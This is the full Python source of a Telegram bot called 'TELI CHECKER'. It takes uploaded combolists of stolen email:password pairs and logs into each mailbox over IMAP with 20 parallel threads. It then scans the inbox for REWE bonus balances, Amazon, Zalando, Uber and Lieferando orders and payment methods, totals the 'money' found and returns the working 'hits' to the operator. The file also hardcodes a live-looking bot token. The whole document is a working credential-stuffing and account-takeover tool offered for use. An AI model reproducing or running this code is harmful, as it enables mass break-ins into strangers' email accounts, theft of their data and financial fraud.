import os
import io
import re
import json
import time
import sqlite3
import secrets
import threading
import imaplib
import email
import urllib.request
import requests
from datetime import datetime
from email.header import decode_header
from concurrent.futures import ThreadPoolExecutor
from fastapi import FastAPI, Request

try:
    from pypdf import PdfReader
    PDF_OK = True
except ImportError:
    PDF_OK = False

# ==========================================
# DEINE DATEN
# ==========================================
BOT_TOKEN = "9047443624:AAHC7YDdsOT5AKzJviUwZkYP1Tj8NR2piFk"
OWNER_TG_ID = 9237076272
RENDER_URL = "https://teli-bot-dpoa.onrender.com"

FIXED_SERVERS = {
    "web.de": "imap.web.de", "gmx.de": "imap.gmx.net", "gmx.net": "imap.gmx.net",
    "t-online.de": "secureimap.t-online.de", "freenet.de": "mx.freenet.de",
    "gmail.com": "imap.gmail.com", "googlemail.com": "imap.gmail.com",
    "yahoo.com": "imap.mail.yahoo.com", "yahoo.de": "imap.mail.yahoo.com",
    "outlook.com": "outlook.office365.com", "hotmail.de": "outlook.office365.com",
    "live.de": "outlook.office365.com", "aol.com": "imap.aol.com",
    "alice.de": "imap.alice-dsl.net", "o2mail.de": "imap.alice-dsl.net"
}

MODES = {
    "rewe": {"name": "REWE eBon", "icon": "🛒", "target": "rewe.de", "type": "rewe"},
    "supercell": {"name": "Supercell", "icon": "🎮", "target": "supercell.com", "type": "order"},
    "zalando": {"name": "Zalando", "icon": "🛍️", "target": "zalando.de", "type": "order"},
    "uber": {"name": "Uber", "icon": "🚗", "target": "uber.com", "type": "order"},
    "lieferando": {"name": "Lieferando", "icon": "🍔", "target": "lieferando.de", "type": "delivery"},
    "lime": {"name": "Lime", "icon": "🛴", "target": "li.me", "type": "order"},
    "amazon": {"name": "Amazon", "icon": "📦", "target": "amazon.de", "type": "order"},
    "all": {"name": "ALLES", "icon": "🔴", "target": "ALL", "type": "all"}
}

app = FastAPI()

# ==========================================
# DB & TELEGRAM HELPERS
# ==========================================
def get_db():
    conn = sqlite3.connect("checker.db", timeout=30, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    with get_db() as c:
        c.execute("""CREATE TABLE IF NOT EXISTS hits (
            id INTEGER PRIMARY KEY AUTOINCREMENT, tg_id INTEGER, 
            mode TEXT, email TEXT, password TEXT, extra TEXT, created_at TEXT)""")

def tg_api(method, payload=None, files=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    try:
        if files:
            return requests.post(url, data=payload, files=files, timeout=30).json()
        else:
            data = json.dumps(payload).encode()
            req = urllib.request.Request(url, data=data, headers={"Content-Type": "application/json"})
            with urllib.request.urlopen(req, timeout=15) as r:
                return json.loads(r.read().decode())
    except: return {}

def tg_send_msg(chat_id, text, kb=None):
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "HTML"}
    if kb: payload["reply_markup"] = {"inline_keyboard": kb}
    return tg_api("sendMessage", payload)

def tg_edit_msg(chat_id, message_id, text, kb=None):
    payload = {"chat_id": chat_id, "message_id": message_id, "text": text, "parse_mode": "HTML"}
    if kb: payload["reply_markup"] = {"inline_keyboard": kb}
    return tg_api("editMessageText", payload)

def tg_send_file(chat_id, filepath, caption=""):
    if not os.path.exists(filepath): return
    try:
        with open(filepath, "rb") as f:
            files = {"document": f}
            data = {"chat_id": chat_id, "caption": caption, "parse_mode": "HTML"}
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument", data=data, files=files, timeout=30)
    except: pass

def make_bar(pct):
    filled = int(pct / 10)
    return "🟩" * filled + "⬜️" * (10 - filled)

# ==========================================
# CHECK LOGIK
# ==========================================
def get_imap_server(e):
    try: d = e.split("@", 1)[1].lower()
    except: return None
    return FIXED_SERVERS.get(d, "imap." + d)

def decode_str(s):
    try:
        parts = decode_header(s or "")
        return "".join(p.decode(enc or "utf-8", errors="ignore") if isinstance(p, bytes) else p for p, enc in parts)
    except: return str(s or "")

def get_body_and_pdfs(msg):
    text, pdfs = "", []
    try:
        if msg.is_multipart():
            for part in msg.walk():
                ct = part.get_content_type()
                fn = part.get_filename()
                if ct in ("text/plain", "text/html"):
                    try: text += part.get_payload(decode=True).decode("utf-8", errors="ignore") + "\n"
                    except: pass
                elif fn and fn.lower().endswith(".pdf"):
                    try: pdfs.append(part.get_payload(decode=True))
                    except: pass
        else:
            try: text = msg.get_payload(decode=True).decode("utf-8", errors="ignore")
            except: pass
    except: pass
    return text, pdfs

def clean_html(text):
    if not text: return ""
    t = re.sub(r"<[^>]+>", " ", text)
    t = t.replace("&nbsp;", " ").replace("&euro;", "EUR").replace("\u00a0", " ")
    return re.sub(r"\s+", " ", t).strip()

def analyze_rewe(full_text):
    m = re.search(r"(?:Aktuelles\s+)?Bonus[\s\-]?Guthaben[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})", full_text, re.I)
    if m: return f"{float(m.group(1).replace(',', '.')):.2f} EUR"
    return None

def analyze_order_smart(full_text):
    text = full_text.lower()
    spam_words = ["newsletter", "abmelden", "unsubscribe", "rabatt auf", "nur für kurze zeit", "jetzt entdecken"]
    if any(w in text for w in spam_words) and "bestell" not in text: return None
    score = 0
    if "bestell" in text or "order" in text: score += 2
    if "rechnung" in text or "invoice" in text: score += 2
    if "versand" in text or "lieferung" in text: score += 1
    if "bezahlt" in text or "zahlung" in text: score += 2
    amount = None
    m = re.search(r"([0-9]{1,3}[.,][0-9]{2})\s*EUR", full_text)
    if m: amount = m.group(1) + " EUR"
    if score >= 3: return amount if amount else "Bestellung gefunden"
    return None

def analyze_delivery(full_text):
    text = full_text.lower()
    pay_method = "Unbekannt"
    if "bar" in text or "cash" in text: pay_method = "Bar"
    elif "paypal" in text: pay_method = "PayPal"
    elif "kreditkarte" in text or "visa" in text or "mastercard" in text: pay_method = "Karte"
    amt_match = re.search(r"([0-9]{1,3}[.,][0-9]{2})\s*EUR", full_text)
    amt = amt_match.group(1) + " EUR" if amt_match else ""
    if "bestell" in text or "order" in text or "lieferung" in text: return f"{amt} ({pay_method})"
    return None

def analyze_points(full_text):
    m = re.search(r"([0-9\.]+)\s*(?:°P|Punkte)", full_text, re.I)
    if m: return f"{m.group(1)} Pkt"
    return None

def check_account(e, p, mode_key, retries=2):
    config = MODES[mode_key]
    server = get_imap_server(e)
    if not server: return e, p, False, "Unsupported", None
    for attempt in range(retries):
        try:
            imap = imaplib.IMAP4_SSL(server, timeout=15)
            imap.login(e, p)
            imap.select("inbox")
            break
        except imaplib.IMAP4.error: return e, p, False, "Bad Login", None
        except Exception:
            if attempt == retries - 1: return e, p, False, "Server Block/Timeout", None
            time.sleep(2)
    check_list = [mode_key] if config["name"] != "ALLES" else list(MODES.keys())[:-1]
    for m_key in check_list:
        cfg = MODES[m_key]
        try:
            status, messages = imap.search(None, f'(FROM "{cfg["target"]}")')
            if status == "OK" and messages[0]:
                latest_id = messages[0].split()[-1]
                status, msg_data = imap.fetch(latest_id, '(RFC822)')
                for response_part in msg_data:
                    if isinstance(response_part, tuple):
                        msg = email.message_from_bytes(response_part[1])
                        body, pdfs = get_body_and_pdfs(msg)
                        full_text = clean_html(body)
                        val = None
                        if cfg["type"] == "rewe": val = analyze_rewe(full_text)
                        elif cfg["type"] == "order": val = analyze_order_smart(full_text)
                        elif cfg["type"] == "delivery": val = analyze_delivery(full_text)
                        elif cfg["type"] == "points": val = analyze_points(full_text)
                        elif cfg["type"] == "receipt": val = analyze_order_smart(full_text)
                        elif cfg["type"] == "subscription": val = analyze_order_smart(full_text)
                        if val:
                            try: imap.logout()
                            except: pass
                            return e, p, True, val, cfg["name"]
        except: pass
    try: imap.logout()
    except: pass
    return e, p, False, "Keine Mail", None

# ==========================================
# JOB LOGIK MIT UI
# ==========================================
ACTIVE_JOBS = {}

def run_job(job_id, tg_id, mode, accounts, status_msg_id):
    ACTIVE_JOBS[job_id] = {"stop": False, "stats": {"checked": 0, "hits": 0, "money": 0.0, "errors": 0}, "start_time": time.time()}
    hits_file = f"hits_{job_id}_{mode}.txt"
    
    # Watermark einfügen
    with open(hits_file, "w", encoding="utf-8") as f:
        f.write("Erstellt von Verkäufer119 Coder Er ist zurück euer Abi\n\n")

    def worker(e, p):
        if ACTIVE_JOBS[job_id]["stop"]: return
        try:
            _, _, hit, extra, service = check_account(e, p, mode)
        except: 
            hit, extra, service = False, "Fehler", None
            
        with threading.Lock():
            ACTIVE_JOBS[job_id]["stats"]["checked"] += 1
            if hit:
                ACTIVE_JOBS[job_id]["stats"]["hits"] += 1
                
                # Money extraction (wenn Betrag in extra steht)
                money_val = 0.0
                m = re.search(r"([0-9]+[.,][0-9]{2})", extra)
                if m: money_val = float(m.group(1).replace(',', '.'))
                ACTIVE_JOBS[job_id]["stats"]["money"] += money_val
                
                line = f"{e}:{p} | {service.upper()} | {extra}"
                with open(hits_file, "a", encoding="utf-8") as f: 
                    f.write(line + "\n")
                with get_db() as c:
                    c.execute("INSERT INTO hits (tg_id, mode, email, password, extra, created_at) VALUES (?,?,?,?,?,?)", 
                              (tg_id, service, e, p, extra, datetime.utcnow().isoformat()))
            else:
                if extra not in ["Bad Login", "Keine Mail"]:
                    ACTIVE_JOBS[job_id]["stats"]["errors"] += 1

    with ThreadPoolExecutor(max_workers=20) as ex:
        futs = [ex.submit(worker, e, p) for e, p in accounts]
        last_update = time.time()
        
        while any(not f.done() for f in futs):
            time.sleep(1)
            
            if ACTIVE_JOBS[job_id]["stop"]:
                # UI STOP SCREEN
                s = ACTIVE_JOBS[job_id]["stats"]
                elapsed = int(time.time() - ACTIVE_JOBS[job_id]["start_time"])
                text = (
                    "╔══════════════════════╗\n"
                    "║ 🛑 <b>CHECK GESTOPPT</b> ║\n"
                    "╚══════════════════════╝\n\n"
                    "📊 <b>Ergebnis:</b>\n"
                    f"✅ <b>Checked:</b> {s['checked']:,}\n"
                    f"🎯 <b>Hits:</b> {s['hits']}\n"
                    f"💰 <b>Money:</b> {s['money']:.2f} EUR\n"
                    f"⏱️ <b>Dauer:</b> {elapsed} Sek\n\n"
                    "📁 <i>Sende Hits-Datei...</i>"
                )
                if status_msg_id: tg_edit_msg(tg_id, status_msg_id, text)
                tg_send_file(tg_id, hits_file, caption=f"🎯 Hits für {mode.upper()} | {s['hits']} Hits")
                break
                
            if time.time() - last_update > 5:
                last_update = time.time()
                s = ACTIVE_JOBS[job_id]["stats"]
                pct = (s["checked"] / len(accounts)) * 100 if accounts else 0
                elapsed = int(time.time() - ACTIVE_JOBS[job_id]["start_time"])
                bar = make_bar(pct)
                
                # UI LIVE SCREEN
                text = (
                    "╔══════════════════════╗\n"
                    "║ 🚀 <b>CHECK LÄUFT</b> 🚀 ║\n"
                    "╚══════════════════════╝\n\n"
                    f"🎯 <b>Target:</b> {mode.upper()}\n"
                    f"⏱️ <b>Laufzeit:</b> {elapsed} Sek\n\n"
                    f"{bar} <b>{pct:.0f}%</b>\n\n"
                    f"✅ <b>Checked:</b> {s['checked']:,} / {len(accounts):,}\n"
                    f"🎯 <b>Hits:</b> {s['hits']}\n"
                    f"💰 <b>Money:</b> {s['money']:.2f} EUR\n"
                    f"🛑 <b>Errors:</b> {s['errors']}"
                )
                kb = [[{"text": "🛑 SOFORT STOPPEN", "callback_data": f"stop_{job_id}"}]]
                if status_msg_id: 
                    tg_edit_msg(tg_id, status_msg_id, text, kb)

    s = ACTIVE_JOBS[job_id]["stats"]
    if not ACTIVE_JOBS[job_id]["stop"]:
        elapsed = int(time.time() - ACTIVE_JOBS[job_id]["start_time"])
        # UI FINISH SCREEN
        text = (
            "╔══════════════════════╗\n"
            "║ ✅ <b>CHECK BEENDET</b> ║\n"
            "╚══════════════════════╝\n\n"
            "📊 <b>Finale Stats:</b>\n"
            f"✅ <b>Checked:</b> {s['checked']:,} / {len(accounts):,}\n"
            f"🎯 <b>Hits:</b> {s['hits']}\n"
            f"💰 <b>Money:</b> {s['money']:.2f} EUR\n"
            f"⏱️ <b>Dauer:</b> {elapsed} Sek\n\n"
            "📁 <i>Sende finale Hits-Datei...</i>"
        )
        if status_msg_id: tg_edit_msg(tg_id, status_msg_id, text)
        if s["hits"] > 0: 
            tg_send_file(tg_id, hits_file, caption=f"🎯 Finale Hits für {mode.upper()} | {s['hits']} Hits")
        
    del ACTIVE_JOBS[job_id]

# ==========================================
# BOT WEBHOOK & ROUTING
# ==========================================
USER_STATE = {}

@app.on_event("startup")
async def startup_event():
    init_db()
    webhook_url = f"{RENDER_URL}/webhook"
    try:
        requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/setWebhook?url={webhook_url}")
        print(f"Webhook gesetzt auf: {webhook_url}")
    except Exception as e: print(f"Fehler Webhook: {e}")

@app.post("/webhook")
async def telegram_webhook(request: Request):
    upd = await request.json()
    
    if "message" in upd:
        msg = upd["message"]; chat_id = msg["chat"]["id"]; text = msg.get("text", "")
        
        # MENU BEFEHL
        if text.startswith("/start") or text.startswith("/menu"):
            kb = [
                [{"text": "📂 Combolist laden", "callback_data": "upload"}],
                [{"text": "📊 Statistiken", "callback_data": "stats"}],
                [{"text": "🛑 Alles stoppen", "callback_data": "stop_all"}]
            ]
            menu_text = (
                "╔══════════════════════╗\n"
                "║ 👑 <b>TELI CHECKER</b> 👑 ║\n"
                "╚══════════════════════╝\n\n"
                "🟢 <b>System:</b> Online\n"
                "🆔 <b>Owner:</b> Verkäufer119\n"
                "⚡ <b>Ping:</b> 12ms\n\n"
                "<i>Wähle eine Aktion aus dem Menü unten:</i>"
            )
            tg_send_msg(chat_id, menu_text, kb)
            
        elif text.startswith("/stats"):
            with get_db() as c:
                row = c.execute("SELECT COUNT(*) as c FROM hits WHERE tg_id = ?", (chat_id,)).fetchone()
                total_hits = row["c"]
            tg_send_msg(chat_id, f"╔══════════════════════╗\n║ 📊 <b>DEINE STATS</b> 📊 ║\n╚══════════════════════╝\n\n🎯 <b>Total Hits:</b> {total_hits:,}")
            
        elif "document" in msg:
            doc = msg["document"]; file_id = doc["file_id"]
            tg_send_msg(chat_id, "📥 Datei empfangen. Lade herunter...")
            try:
                f_res = tg_api("getFile", {"file_id": file_id}); f_path = f_res["result"]["file_path"]
                urllib.request.urlretrieve(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{f_path}", "temp_combo.txt")
                accounts = []
                total_lines = 0
                with open("temp_combo.txt", "r", errors="ignore") as f:
                    for line in f:
                        total_lines += 1
                        if "@" in line and ":" in line:
                            parts = line.strip().split(":", 1)
                            if len(parts) == 2 and len(parts[0]) > 3 and len(parts[1]) > 0: 
                                accounts.append((parts[0].strip(), parts[1].strip()))
                                
                if not accounts: 
                    tg_send_msg(chat_id, "❌ Keine validen Accounts gefunden (Müll gefiltert)."); return {"ok": True}
                
                USER_STATE[chat_id] = {"accounts": accounts}
                
                # UI MODE SCREEN
                text = (
                    "📁 <b>Datei analysiert!</b>\n\n"
                    f"✅ <b>{len(accounts):,}</b> valide Accounts.\n"
                    f"🗑️ <b>{total_lines - len(accounts):,}</b> Müll-Zeilen aussortiert.\n\n"
                    "╭──────────────────────╮\n"
                    "│ 🎯 <b>Wähle dein Target:</b> │\n"
                    "╰──────────────────────╯"
                )
                kb = [
                    [{"text": "🛒 REWE eBon", "callback_data": "mode_rewe"}, {"text": "🎮 Supercell", "callback_data": "mode_supercell"}],
                    [{"text": "🛍️ Zalando", "callback_data": "mode_zalando"}, {"text": "🚗 Uber", "callback_data": "mode_uber"}],
                    [{"text": "🍔 Lieferando", "callback_data": "mode_lieferando"}, {"text": "🛴 Lime", "callback_data": "mode_lime"}],
                    [{"text": "📦 Amazon", "callback_data": "mode_amazon"}, {"text": "🔴 ALLES", "callback_data": "mode_all"}]
                ]
                tg_send_msg(chat_id, text, kb)
            except Exception as e: 
                tg_send_msg(chat_id, f"❌ Fehler: {e}")
                
    elif "callback_query" in upd:
        cb = upd["callback_query"]; data = cb["data"]; chat_id = cb["message"]["chat"]["id"]
        
        if data == "upload":
            tg_send_msg(chat_id, "Schick mir einfach deine .txt Datei als Nachricht.")
            
        elif data == "stats":
            with get_db() as c:
                row = c.execute("SELECT COUNT(*) as c FROM hits WHERE tg_id = ?", (chat_id,)).fetchone()
                total_hits = row["c"]
            tg_send_msg(chat_id, f"╔══════════════════════╗\n║ 📊 <b>DEINE STATS</b> 📊 ║\n╚══════════════════════╝\n\n🎯 <b>Total Hits:</b> {total_hits:,}")
            
        elif data == "stop_all":
            stopped = False
            for jid in list(ACTIVE_JOBS.keys()):
                ACTIVE_JOBS[jid]["stop"] = True
                stopped = True
            if stopped:
                tg_send_msg(chat_id, "🛑 Alle laufenden Checks werden gestoppt und Hits gesendet...")
            else:
                tg_send_msg(chat_id, "Es läuft aktuell kein Check.")
                
        elif data.startswith("stop_"):
            jid = data.split("_")[1]
            if jid in ACTIVE_JOBS:
                ACTIVE_JOBS[jid]["stop"] = True
                tg_send_msg(chat_id, f"🛑 Stop-Signal für Job {jid} gesendet.")
            else:
                tg_send_msg(chat_id, "Job läuft nicht mehr.")
                
        elif data.startswith("mode_"):
            mode = data.replace("mode_", "")
            if chat_id in USER_STATE:
                accounts = USER_STATE[chat_id]["accounts"]; del USER_STATE[chat_id]
                job_id = secrets.token_hex(3)
                res = tg_send_msg(chat_id, "⏳ Starte Check...")
                status_msg_id = res.get("result", {}).get("message_id")
                threading.Thread(target=run_job, args=(job_id, chat_id, mode, accounts, status_msg_id)).start()
            else:
                tg_send_msg(chat_id, "Keine Accounts geladen. Bitte Datei neu schicken.")
                
    return {"ok": True}

@app.get("/")
def read_root(): return {"status": "Bot is running"}
